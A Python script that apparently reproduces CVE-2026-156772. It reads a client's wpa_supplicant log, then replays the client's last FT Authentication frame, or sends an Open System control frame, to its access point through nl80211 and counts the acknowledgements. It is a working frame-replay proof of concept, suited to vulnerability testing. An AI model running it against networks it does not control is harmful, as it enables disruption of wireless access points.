#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0
"""ft-replay.py IF BSSID FREQ LOG replay|open [N]
What CVE-2026-156772 is about, from the client's own radio: the client's last FT Authentication frame a second time
(replay), or an Open System one (open, the control), N times, to the AP it is associated with. LOG is the client's
wpa_supplicant log (-dd), which has the elements of the frame. No monitor interface: nl80211 FRAME, the client's own address.
Prints sent=<n> ack=<n> ies=<bytes>."""
import re, select, socket, struct, sys, time
FAM, CMD_FRAME, CMD_STATUS = b'nl80211', 59, 60
IFINDEX, FREQ, FRAME, ACK = 3, 38, 51, 92

def attr(t, d): return struct.pack('=HH', len(d) + 4, t) + d + b'\0' * (-len(d) % 4)
def attrs(b):
    r = {}
    while len(b) >= 4:
        n, t = struct.unpack('=HH', b[:4])
        if n < 4: break
        r[t & 0x3fff] = b[4:n]; b = b[(n + 3) & ~3:]
    return r

def last_ies(log):
    ies = found = None
    for l in open(log, errors='replace'):
        m = re.search(r'\* IEs - hexdump\(len=(\d+)\): ([0-9a-f ]+)$', l.rstrip('\n'))
        if m:
            ies = bytes.fromhex(m[2]); ies = ies if len(ies) == int(m[1]) else None
        elif '* IEs' in l: ies = None
        elif re.search(r'\* Auth Type 2$', l.rstrip()) and ies: found = ies
    return found

def main():
    ifn, bssid, freq, log, mode = sys.argv[1:6]; n = int(sys.argv[6]) if len(sys.argv) > 6 else 1
    ies = last_ies(log) if mode == 'replay' else b''
    if ies is None: print('sent=0 ack=0 ies=NONE'); return 1
    mac = lambda a: bytes.fromhex(a.replace(':', '')); me = mac(open('/sys/class/net/%s/address' % ifn).read().strip())
    ap = mac(bssid); frame = struct.pack('<HH', 0x00b0, 0) + ap + me + ap + b'\0\0' + struct.pack('<HHH', 2 if mode == 'replay' else 0, 1, 0) + ies
    s = socket.socket(socket.AF_NETLINK, socket.SOCK_RAW, 16); s.bind((0, 0)); seq = 1; fid = 0; ev = []
    def ask(typ, cmd, payload):
        nonlocal seq
        seq += 1; m = struct.pack('=BBH', cmd, 1, 0) + payload; s.send(struct.pack('=IHHII', len(m) + 16, typ, 5, seq, 0) + m); out = {}
        while True:
            b = s.recv(65536)
            while len(b) >= 16:
                ln, t, _, q, _ = struct.unpack('=IHHII', b[:16]); body = b[16:ln]; b = b[(ln + 3) & ~3:]
                if t == fid and q != seq: ev.append((body[0], attrs(body[4:])))     # an event before the answer
                if q != seq: continue
                if t == 2:
                    e = struct.unpack('=i', body[:4])[0]
                    if e: raise OSError(-e, 'nl80211 command %d: errno %d' % (cmd, -e))
                    return out
                out = attrs(body[4:])
    fam = ask(16, 3, attr(2, FAM + b'\0')); fid = struct.unpack('=H', fam[1])[0]
    grp = None; g = fam[7]
    for v in attrs(g).values():
        a = attrs(v)
        if a[1].rstrip(b'\0') == b'mlme': grp = struct.unpack('=I', a[2])[0]
    s.setsockopt(270, 1, grp)       # NETLINK_ADD_MEMBERSHIP: the ACK is reported there
    idx = socket.if_nametoindex(ifn); sent = ack = 0
    for _ in range(n):
        ask(fid, CMD_FRAME, attr(IFINDEX, struct.pack('=I', idx)) + attr(FREQ, struct.pack('=I', int(freq))) + attr(FRAME, frame)); sent += 1
        end = time.monotonic() + 0.5
        while True:
            hit = [a for c, a in ev if c == CMD_STATUS and a.get(FRAME, b'')[:2] == b'\xb0\0']; ev.clear()
            if hit: ack += ACK in hit[0]; break
            w = end - time.monotonic()
            if w <= 0 or not select.select([s], [], [], w)[0]: break
            b = s.recv(65536)
            if len(b) > 20 and struct.unpack('=H', b[4:6])[0] == fid: ev.append((b[16], attrs(b[20:])))
    print('sent=%d ack=%d ies=%d' % (sent, ack, len(ies))); return 0
if __name__ == '__main__': sys.exit(main())
